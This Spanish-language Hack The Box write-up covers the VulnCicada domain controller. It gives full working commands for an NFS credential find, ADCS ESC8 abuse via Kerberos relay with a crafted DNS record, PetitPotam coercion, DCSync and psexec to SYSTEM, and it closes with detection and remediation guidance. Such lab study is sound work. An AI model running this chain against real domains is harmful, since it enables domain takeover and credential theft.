---
title: "HTB — VulnCicada"
date: 2026-12-19 18:00:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, active-directory, medium, nfs, kerberos, adcs, esc8, kerberos-relay, adidns, petitpotam, certipy, bloodyad, dcsync, secretsdump]
logo: logo.png
image:
  path: banner.png
  alt: "VulnCicada — Hack The Box"
description: "Un dominio sin NTLM: una contraseña escrita en un pósit dentro de una imagen de un share NFS, una CA con inscripción web por HTTP (ESC8) y un relay de Kerberos con un registro DNS 'mágico' que se salta el bloqueo de self-relay para conseguir el certificado del propio DC."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box (máquina de VulnLab) |
| SO | Windows Server (controlador de dominio `DC-JPQ225`, dominio `cicada.vl`) |
| Dificultad | Medium |
| IP | `<IP_VULNCICADA>` |
| Técnicas | NFS exportado a todos · Contraseña en una imagen · Autenticación solo por Kerberos (NTLM desactivado) · ADCS ESC8 (Web Enrollment por HTTP) · Relay de Kerberos sobre SMB con registro DNS manipulado (CredMarshal) · Coerción con PetitPotam · Certificado de cuenta de máquina → TGT + hash NT · DCSync con ccache · psexec por Kerberos |

VulnCicada es corta pero muy instructiva, porque obliga a trabajar **sin NTLM**. Casi todo lo que solemos hacer por costumbre (spray por SMB, pass-the-hash, relay NTLM) aquí falla con `STATUS_NOT_SUPPORTED`, y hay que pasarlo todo por Kerberos.

La entrada es un share **NFS** abierto a todo el mundo que expone las carpetas de perfil de los usuarios. En la de `Rosie.Powell` hay una imagen, `marketing.png`, con una **contraseña escrita en un pósit**. Con ella, y ya por Kerberos, vemos el share `CertEnroll`: hay **ADCS**. `certipy` dice que la CA tiene la **inscripción web por HTTP** activa (**ESC8**). El problema es que ESC8 se explota normalmente con un relay NTLM del DC hacia sí mismo, y aquí NTLM está apagado y el self-relay está bloqueado. La solución es un **relay de Kerberos sobre SMB**: creamos un registro DNS con un nombre especial (el nombre del DC + una estructura `CREDENTIAL_TARGET_INFORMATION` serializada) que apunta a nuestra IP, forzamos al DC a autenticarse contra ese nombre con **PetitPotam**, y el DC nos manda un ticket de servicio **para sí mismo** que reenviamos a `/certsrv`. Resultado: un certificado como `DC-JPQ225$`, su TGT, **DCSync** y Administrator.

> [!note] Cadena de ataque
> nmap (DC + 80 IIS + 2049 NFS) → `showmount`: `/profiles (everyone)` → montar en la carpeta de la máquina → `Rosie.Powell/marketing.png` → contraseña en un pósit → SMB con NTLM: `STATUS_NOT_SUPPORTED` → `ntpdate` + `nxc -k` → share `CertEnroll` (ADCS) → `certipy-ad find -k -vulnerable`: ESC8 → `bloodyAD add dnsRecord` con el nombre mágico → `certipy-ad relay -template DomainController` → `nxc -M coerce_plus METHOD=PetitPotam` → certificado de `DC-JPQ225$` → `certipy-ad auth` → ccache del DC → `impacket-secretsdump -k` (DCSync) → hash de Administrator → PtH falla (NTLM off) → `impacket-getTGT -hashes` → `impacket-psexec -k` → SYSTEM.

## Reconocimiento

```bash
export IP=<IP_VULNCICADA>
sudo nmap -p- --min-rate 1000 -T4 -Pn $IP -oN nmap/ports.txt
sudo nmap -sCV -Pn -p53,80,88,111,135,139,389,445,2049,3389,5985 $IP -oN nmap/detail.txt
```

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
111/tcp  open  rpcbind       2-4 (RPC #100000)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
445/tcp  open  microsoft-ds?
2049/tcp open  mountd        1-4 (RPC #100021)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
...
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
```

Un controlador de dominio (`DC-JPQ225.cicada.vl`) con dos cosas fuera de lo normal: **IIS en el 80** (la página por defecto, pero en un DC con ADCS suele significar `/certsrv`) y **NFS** (111 + 2049), que en Windows no es habitual.

```bash
echo "$IP DC-JPQ225.cicada.vl cicada.vl" | sudo tee -a /etc/hosts
```

## NFS: la contraseña en la imagen

```bash
showmount -e $IP
```

```text
Export list for <IP_VULNCICADA>:
/profiles (everyone)
```

Un export para **everyone**. Lo montamos dentro de la carpeta de la máquina (nunca en `/mnt`, para no mezclar cosas entre máquinas):

```bash
mkdir -p nfs
sudo mount -t nfs -o rw $IP:/profiles ./nfs
tree nfs
```

```text
nfs
├── Administrator
│   ├── Documents
│   │   ├── $RECYCLE.BIN
│   │   │   └── desktop.ini
│   │   └── desktop.ini
│   └── vacation.png
├── Daniel.Marshall
├── Debra.Wright
...
├── Rosie.Powell
│   ├── Documents
│   │   ├── $RECYCLE.BIN
│   │   │   └── desktop.ini
│   │   └── desktop.ini
│   └── marketing.png
└── Shirley.West
```

Son las carpetas de perfil de los usuarios del dominio: ya tenemos una **lista de usuarios** gratis. Lo único con contenido son dos imágenes. Las copiamos fuera del montaje para mirarlas tranquilos:

```bash
cp nfs/Administrator/vacation.png nfs/Rosie.Powell/marketing.png .
```

`vacation.png` es una foto sin más. `marketing.png`, en cambio, muestra un escritorio con un **pósit** pegado en el monitor, y en el pósit hay una contraseña: `<PASS_ROSIE>`.

> [!tip] Abre las imágenes
> En las máquinas "de oficina" las capturas, fotos y documentos son parte de la enumeración. Una contraseña en un pósit, en un fondo de pantalla o en una pizarra es un clásico.

## Sin NTLM: todo por Kerberos

El primer intento, como siempre, por SMB:

```bash
nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p '<PASS_ROSIE>'
```

```text
SMB  <IP_VULNCICADA>  445  <IP_VULNCICADA>  [*] x64 (name:<IP_VULNCICADA>) (domain:<IP_VULNCICADA>) (signing:True) (SMBv1:False) (NTLM:False)
SMB  <IP_VULNCICADA>  445  <IP_VULNCICADA>  [-] <IP_VULNCICADA>\Rosie.Powell:<PASS_ROSIE> STATUS_NOT_SUPPORTED
```

`STATUS_NOT_SUPPORTED` y `(NTLM:False)`: el dominio tiene **NTLM desactivado**. No es que la contraseña esté mal, es que el DC no acepta ese tipo de autenticación. Toca Kerberos, y Kerberos necesita el **reloj sincronizado** con el DC:

```bash
sudo ntpdate $IP
nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p '<PASS_ROSIE>' -k --shares
```

```text
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  [+] cicada.vl\Rosie.Powell:<PASS_ROSIE>
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  [*] Enumerated shares
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  Share           Permissions     Remark
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  -----           -----------     ------
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  ADMIN$                          Remote Admin
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  C$                              Default share
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  CertEnroll      READ            Active Directory Certificate Services share
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  IPC$            READ            Remote IPC
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  NETLOGON        READ            Logon server share
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  profiles$       READ,WRITE
SMB  DC-JPQ225.cicada.vl  445  DC-JPQ225  SYSVOL          READ            Logon server share
```

> [!warning] Con Kerberos, usa siempre el nombre (FQDN), no la IP
> El ticket se pide para un SPN como `cifs/DC-JPQ225.cicada.vl`. Con la IP no hay SPN que pedir y la autenticación falla. Por eso `/etc/hosts` es imprescindible.

`profiles$` es el mismo contenido del NFS. Lo interesante es **`CertEnroll`**: el dominio tiene **Active Directory Certificate Services**.

## ADCS: ESC8

```bash
certipy-ad find -target DC-JPQ225.cicada.vl -u Rosie.Powell@cicada.vl -p '<PASS_ROSIE>' -k -vulnerable -stdout
```

```text
Certificate Authorities
  0
    CA Name                             : cicada-DC-JPQ225-CA
    DNS Name                            : DC-JPQ225.cicada.vl
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    ...
      Enroll                            : CICADA.VL\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates                   : [!] Could not find any certificate templates
```

Ninguna plantilla vulnerable, pero la **CA** sí: la inscripción web (`/certsrv`) está publicada por **HTTP** y sin protección contra relay. Eso es **ESC8**: si conseguimos que una cuenta se autentique contra nosotros y **reenviamos** esa autenticación a `/certsrv`, la CA nos emite un certificado **a nombre de esa cuenta**. Si la cuenta es el propio DC (plantilla `DomainController`), con su certificado podemos hacer DCSync.

El ESC8 de manual es: coerción del DC (PetitPotam, PrinterBug…) → `ntlmrelayx` → `/certsrv`. Aquí no sirve por dos motivos:

1. **NTLM está desactivado**, así que no hay nada NTLM que reenviar.
2. Aunque lo estuviera, el DC y la CA son **la misma máquina**, y Windows bloquea el **relay de una máquina hacia sí misma**.

## Relay de Kerberos con un registro DNS "mágico"

La salida es **relay de Kerberos**. La idea (publicada por James Forshaw y desarrollada por Synacktiv) es esta:

- Cuando un cliente SMB de Windows se conecta a un servidor, pide un ticket de Kerberos para el SPN `cifs/<nombre>`, donde el nombre es **el que le dimos**.
- Si el nombre es `DC-JPQ225` seguido de una estructura **`CREDENTIAL_TARGET_INFORMATION`** serializada (la cadena `1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA`), Windows la **recorta** al calcular el SPN y pide un ticket para **`cifs/DC-JPQ225`**, es decir, para el propio DC.
- Pero la conexión TCP va a donde resuelva el nombre **completo**. Si registramos ese nombre en el DNS del dominio apuntando a **nuestra IP**, el DC nos manda a nosotros un ticket válido **para sí mismo**, que podemos reenviar a `http://dc-jpq225.cicada.vl/certsrv`.

Así nos saltamos las dos restricciones: no hay NTLM, y para el DC no hay "relay a sí mismo" porque cree que habla con otra máquina.

### 1. El registro DNS

Cualquier usuario autenticado puede crear registros en la zona ADIDNS del dominio por defecto:

```bash
bloodyAD -u Rosie.Powell -p '<PASS_ROSIE>' -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA <IP_ATACANTE>
```

```text
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

### 2. El relay

`certipy` 5.x trae el modo `relay`, que escucha en SMB (445), recibe la autenticación Kerberos y la reenvía a la inscripción web:

```bash
sudo -E env "PATH=$PATH" certipy-ad relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController -subject 'CN=DC-JPQ225,CN=Computer,DC=cicada,DC=vl' -timeout 300
```

```text
[*] Targeting http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
```

> [!tip] `sudo -E env "PATH=$PATH"`
> El 445 es un puerto privilegiado, así que hace falta `sudo`. Si `certipy-ad` está en un entorno de usuario (pipx, venv), `sudo` a secas no lo encuentra: así le pasamos el `PATH` actual.

### 3. La coerción

En otra terminal, forzamos al DC a conectarse por SMB al nombre mágico con **PetitPotam** (MS-EFSR). El módulo `coerce_plus` de NetExec lo hace por Kerberos:

```bash
nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p '<PASS_ROSIE>' -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam
```

En la ventana del relay:

```text
[*] (SMB): Received connection from <IP_VULNCICADA>, attacking target http://dc-jpq225.cicada.vl
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] (SMB): Authenticating connection from /@<IP_VULNCICADA> against http://dc-jpq225.cicada.vl SUCCEED [1]
[*] Requesting certificate for '\\' based on the template 'DomainController'
[*] http:///@dc-jpq225.cicada.vl [1] -> HTTP Request: POST http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Certificate issued with request ID 91
[*] Retrieving certificate for request ID: 91
[*] Got certificate with subject: CN=DC-JPQ225.cicada.vl
[*] Got certificate with DNS Host Name 'DC-JPQ225.cicada.vl'
[*] Certificate object SID is '<SID_DOMINIO>-1000'
[*] Saving certificate and private key to 'dc-jpq225.pfx'
[*] Wrote certificate and private key to 'dc-jpq225.pfx'
```

Certificado del DC en `dc-jpq225.pfx`.

> [!warning] Dos tropiezos con certipy 5.1.0
> - **Sin `-subject`** la petición fallaba con un error del tipo `Attribute's length must be >= 1 and <= 64, but it was 0`: el relay no conoce el nombre de la cuenta (fíjate en el `'\\'` de la salida) y manda un *subject* vacío. Pasarle `-subject 'CN=DC-JPQ225,CN=Computer,DC=cicada,DC=vl'` lo arregla.
> - **`Error during web certificate request: timed out`**: el DC suele mandar **una segunda conexión** justo después de la primera, y esa segunda pisa la sesión HTTP mientras la primera está haciendo el POST. Lo que funcionó: `-timeout 300` y lanzar la coerción **una sola vez**, sin repetirla aunque tarde.

## DC-JPQ225$ → DCSync

Con el certificado pedimos un TGT como la cuenta de máquina del DC (PKINIT). `certipy` además saca su hash NT con UnPAC-the-hash:

```bash
certipy-ad auth -pfx dc-jpq225.pfx -dc-ip $IP
```

```text
[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: '<SID_DOMINIO>-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:<NT_HASH_DC>
```

El hash del DC no nos sirve de mucho sin NTLM, pero el **ccache** sí. La cuenta de máquina de un DC tiene derechos de replicación, así que podemos hacer **DCSync** con su ticket:

```bash
export KRB5CCNAME=dc-jpq225.ccache
impacket-secretsdump -k -no-pass 'cicada.vl/dc-jpq225$@DC-JPQ225.cicada.vl' -just-dc-user administrator
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:<AES256_ADMIN>
...
```

> [!note] En Kali, impacket lleva prefijo
> `secretsdump.py` no existe en el `PATH` de Kali: los scripts se llaman `impacket-secretsdump`, `impacket-psexec`, `impacket-getTGT`…

## Administrator: pass-the-hash… por Kerberos

El reflejo es hacer pass-the-hash:

```bash
impacket-psexec cicada.vl/administrator@DC-JPQ225.cicada.vl -hashes :<NT_HASH_ADMIN>
```

```text
[-] SMB SessionError: code: 0xc00000bb - STATUS_NOT_SUPPORTED - The request is not supported.
```

Otra vez NTLM. Pero el hash NT **es** la clave RC4 de Kerberos de la cuenta, así que podemos pedir un TGT con él (*overpass-the-hash*) y usar psexec con Kerberos:

```bash
impacket-getTGT cicada.vl/administrator -hashes :<NT_HASH_ADMIN>
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass cicada.vl/administrator@DC-JPQ225.cicada.vl
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Las dos flags están en `C:\Users\Administrator\Desktop`.

> [!tip] Shell semiinteractiva: un comando por línea
> Al pegar dos `type` seguidos en psexec se mezclaron en una sola línea (`...user.txttype C:\...`) y salió `The system cannot find the file specified`. En estas shells, pega los comandos de uno en uno.

## Limpieza

- Borrar el registro DNS mágico: `bloodyAD ... -k --host DC-JPQ225.cicada.vl remove dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA <IP_ATACANTE>`.
- Desmontar el NFS: `sudo umount ./nfs`.
- En la máquina atacante: `dc-jpq225.pfx`, los `.ccache`, el volcado de secretsdump y la línea de `/etc/hosts`.
- El certificado emitido para el DC sigue siendo válido: en un entorno real habría que **revocarlo** en la CA (petición 91).

## Lecciones aprendidas

- **NFS en un Windows es raro, así que míralo:** `showmount -e`, monta en la carpeta de la máquina y revisa todo, imágenes incluidas.
- **`STATUS_NOT_SUPPORTED` + `(NTLM:False)` no es "contraseña incorrecta":** es que NTLM está apagado. Cambia a Kerberos: `ntpdate`, FQDN en `/etc/hosts` y `-k` en todas las herramientas.
- **Share `CertEnroll` = ADCS** → `certipy find -vulnerable` siempre, también la sección de la **CA** (ESC8, ESC6, ESC16…), no solo las plantillas.
- **ESC8 cuando la CA es el propio DC y no hay NTLM:** relay de Kerberos con el registro DNS `<DC>1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA` + `certipy relay` + `coerce_plus`.
- **certipy relay:** pasa `-subject` si el nombre sale vacío, sube `-timeout` y coerce **una sola vez**.
- **Certificado de cuenta de máquina del DC → `certipy auth` → ccache → DCSync** con `secretsdump -k -no-pass`.
- **Sin NTLM, el hash NT sigue valiendo:** `getTGT -hashes` (overpass-the-hash) y luego `-k -no-pass`.

## Cadena de ataque

```text
nmap → DC-JPQ225.cicada.vl + IIS 80 + NFS 2049
  → showmount: /profiles (everyone) → mount en ./nfs
  → Rosie.Powell/marketing.png → contraseña en un pósit
  → nxc smb: STATUS_NOT_SUPPORTED (NTLM off) → ntpdate + nxc -k
  → --shares: CertEnroll → ADCS
  → certipy-ad find -k -vulnerable → CA con Web Enrollment HTTP (ESC8)
  → bloodyAD add dnsRecord DC-JPQ2251UWhRC...AYBAAAA → IP atacante
  → certipy-ad relay -template DomainController -subject ... -timeout 300
  → nxc -M coerce_plus METHOD=PetitPotam LISTENER=<nombre mágico>
  → el DC pide ticket para cifs/DC-JPQ225 y lo manda a nuestra IP → relay a /certsrv
  → dc-jpq225.pfx → certipy-ad auth → dc-jpq225.ccache
  → impacket-secretsdump -k -no-pass (DCSync) → NT de Administrator
  → psexec PtH: STATUS_NOT_SUPPORTED → impacket-getTGT -hashes → psexec -k → SYSTEM
```

## Visión defensiva

- **Detección:** montajes NFS anónimos desde IPs de usuarios; creación de registros DNS por usuarios normales (5136 sobre objetos `dnsNode`), sobre todo con nombres largos que empiezan por el nombre de un servidor; llamadas a MS-EFSR (`EfsRpcOpenFileRaw` y familia) contra el DC; peticiones a `/certsrv` autenticadas como la cuenta de máquina del DC desde una IP que no es la del DC; certificados emitidos con la plantilla `DomainController` fuera de la autoinscripción (4886/4887); TGT por PKINIT para la cuenta del DC desde otra IP (4768 con datos de certificado); replicación DRSUAPI desde algo que no es un DC (4662 con los GUID de replicación).
- **Mitigación:** no exportar perfiles por NFS (y menos a `everyone`); no dejar contraseñas visibles en imágenes; deshabilitar la inscripción web por HTTP o forzar **HTTPS con Extended Protection for Authentication (EPA)**; quitar el permiso de *Authenticated Users* para crear registros en la zona ADIDNS; filtrar EFSRPC (RPC filters) o parchear PetitPotam; no instalar la CA en el propio DC.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| Export NFS `/profiles` accesible a todos | Alto | Restringir el export a hosts concretos o retirarlo; no publicar perfiles de usuario |
| Contraseña visible en una imagen del perfil | Alto | Cambiar la contraseña; formación; no guardar credenciales en notas físicas ni capturas |
| CA con inscripción web por HTTP (ESC8) | Crítico | Desactivar Web Enrollment o servirlo solo por HTTPS con EPA y `Require SSL`; deshabilitar NTLM y Kerberos sin *channel binding* en IIS |
| Cualquier usuario puede crear registros ADIDNS | Alto | Quitar *Create all child objects* a *Authenticated Users* en la zona; vigilar nombres con `1UWhRC` |
| Coerción de autenticación (PetitPotam) sin filtrar | Alto | Aplicar parches y filtros RPC para MS-EFSR; deshabilitar el servicio EFS donde no haga falta |
| CA instalada en el controlador de dominio | Medio | Separar la CA en un servidor de nivel 0 dedicado; revocar el certificado emitido y rotar la contraseña de la cuenta del DC |
